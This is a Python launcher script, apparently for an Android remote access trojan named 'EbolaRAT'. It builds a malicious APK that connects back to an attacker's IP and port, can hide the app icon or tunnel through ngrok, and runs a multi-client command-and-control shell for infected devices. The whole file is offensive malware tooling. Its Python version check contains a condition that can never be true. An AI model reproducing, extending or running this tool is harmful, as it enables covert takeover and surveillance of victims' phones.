#!/usr/bin/python
# -*- coding: utf-8 -*-

from utils import *
import argparse
import sys
import platform
import socket
try:
    from pyngrok import ngrok, conf
except ImportError:
    # [FIX] pyngrok n'est necessaire que pour --ngrok ; ne plus bloquer le demarrage sinon
    ngrok = None
    conf = None

from multiclient_server import MultiClientServer, DEFAULT_PORT

clearDirec()

#    ______        ___     ___     _____    ___    ____    ________
#   / ____/       / _ |   / _ |   / __ |  / _ |  / __ \  /  __  __/
#  / __/         / / / | / / / | | |_/ | / / / | | |_/ / /  / /  / /
# / /___        / /_/ | / /_/ | |  __  / /_/ | | _, _/ / / /__ 
#/_____/       \______/ \____/  |_| |_| \____/ |_| |_|  /_/  /____/
#                        - By stevolkov


parser = argparse.ArgumentParser(usage="%(prog)s [--build] [--shell] [-i <IP> -p <PORT> -o <apk name>] [--legacy]")
parser.add_argument('--build', help='For Building the apk', action='store_true')
parser.add_argument('--shell', help='For getting the Interpreter (multi-client by default)', action='store_true')
parser.add_argument('--legacy', help='Use legacy mono-client shell (get_shell)', action='store_true')
parser.add_argument('--ngrok', help='For using ngrok', action='store_true')
parser.add_argument('-i', '--ip', metavar="<IP>", type=str, help='Enter the IP')
parser.add_argument('-p', '--port', metavar="<Port>", type=str, help='Enter the Port')
parser.add_argument('-o', '--output', metavar="<Apk Name>", type=str, help='Enter the apk Name')
parser.add_argument('-icon', '--icon', help='Visible Icon', action='store_true')
parser.add_argument('--token', metavar="<TOKEN>", type=str,
                    help='Shared secret attendu dans hello (defaut: env EBOLARAT_TOKEN)')
args = parser.parse_args()


if float(platform.python_version()[:3]) < 3.6 and float(platform.python_version()[:3]) > 3.8:
    print(stdOutput("error") + "\033[1mPython version should be between 3.6 to 3.8")
    sys.exit()

if args.build:
    port_ = args.port
    icon = True if args.icon else None
    if args.ngrok:
        if ngrok is None or conf is None:
            print(stdOutput("error") + "\033[1mpyngrok requis uniquement pour --ngrok : pip install pyngrok\033[0m")
            sys.exit(1)
        conf.get_default().monitor_thread = False
        port = 8000 if not port_ else port_
        tcp_tunnel = ngrok.connect(port, "tcp")
        ngrok_process = ngrok.get_ngrok_process()
        domain, port = tcp_tunnel.public_url[6:].split(":")
        ip = socket.gethostbyname(domain)
        print(stdOutput("info") + "\033[1mTunnel_IP: %s PORT: %s" % (ip, port))
        if not build(ip, port, args.output, True, port_, icon, token=args.token):
            sys.exit(1)
    else:
        if args.ip and args.port:
            if not build(args.ip, port_, args.output, False, None, icon, token=args.token):
                sys.exit(1)
        else:
            print(stdOutput("error") + "\033[1mArguments Missing")

if args.shell:
    if args.ip and args.port:
        if args.legacy:
            print(stdOutput("warning") + "\033[1mMode legacy mono-client active\033[0m")
            get_shell(args.ip, args.port)
        else:
            server = MultiClientServer(host=args.ip, port=int(args.port),
                                       auth_token=args.token)
            try:
                server.start()
                server.cli_loop()
            except KeyboardInterrupt:
                print("\n" + stdOutput("info") + "Arret demande par l'utilisateur")
                server.stop()
    else:
        print(stdOutput("error") + "\033[1mArguments Missing\033[0m")
